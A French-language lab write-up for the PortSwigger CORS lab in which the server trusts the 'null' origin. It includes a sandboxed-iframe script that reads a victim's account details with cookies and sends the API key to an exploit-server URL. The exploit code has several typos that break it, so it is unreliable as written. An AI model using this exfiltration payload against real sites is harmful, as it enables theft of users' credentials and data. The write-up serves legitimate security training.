---
icon: shuffle
---

# CORS — origine null considérée comme fiable

### CORS vulnerability with trusted null origin

{% embed url="https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack" %}

Exploiter une configuration CORS vulnérable qui fait confiance à l’origine `"null"`. L’objectif du labo est de récupérer la clé API de l’administrateur via une requête CORS (avec `credentials`) et d’uploader le code sur l’exploit server. Le labo est résolu lorsque la clé API de l’administrateur est soumise avec succès.

* Le serveur renvoie `Access-Control-Allow-Credentials: true`.

<figure><img src="../../.gitbook/assets/{F14DF671-1D17-46A2-AB9F-F3A775778B8C}.png" alt=""><figcaption></figcaption></figure>

Quand on envoie l’en-tête `Origin: jord4n.pro`, on ne voit **pas** le domaine reflété.

<figure><img src="../../.gitbook/assets/{CF9635A6-38F2-45F1-A377-3B6F8EF364F5}.png" alt=""><figcaption></figcaption></figure>

En revanche, quand on envoie `Origin: null`, la réponse accepte et reflète cette valeur.

<figure><img src="../../.gitbook/assets/{089F3980-7237-4145-B15D-BE7AAE033760}.png" alt=""><figcaption></figcaption></figure>

Forcer l’envoi d’une requête depuis une page dont l’origine est `null` (par exemple via un `iframe` utilisant `srcdoc`) afin que la réponse CORS considère l’origine comme digne de confiance et renvoie les données (avec les cookies grâce à `withCredentials`).

```javascript
<iframe sandbox="allow-scripts" srcdoc="<<script> 
    varrreq = new XMLHttpRequest();
    req.onload = function() {
    location = "https://exploit-0a3a00ab047b89dd8023021101ef0012.exploit-server.net/?apikey=" + btoa(req.responseText);
    );
    req.open("GET", "https://0a280071045626f880090316003b0053.web-security-academy.net/accountDetails", true);
    req.withCredentials = true;
    req.send();
</script>"></iframe>
```

<figure><img src="../../.gitbook/assets/{CD4C44D4-A7FB-476E-B5B0-8E288F1E9EBE}.png" alt=""><figcaption></figcaption></figure>

> Note : le principe est d’exécuter ce code depuis une origine `null` (iframe `srcdoc`) pour que la réponse CORS, qui accepte `null`, renvoie les données sensibles en incluant les cookies.

La clé récupérée, décodée depuis le Base64 :

```bash
echo "NkhBVGdaVWdUb0t2QU5PbXNzanRyY1pDRlpUQUVFYjk=" | base64 -d; echo
6HATgZUgToKvANOmssjtrcZCFZTAEEb9
```
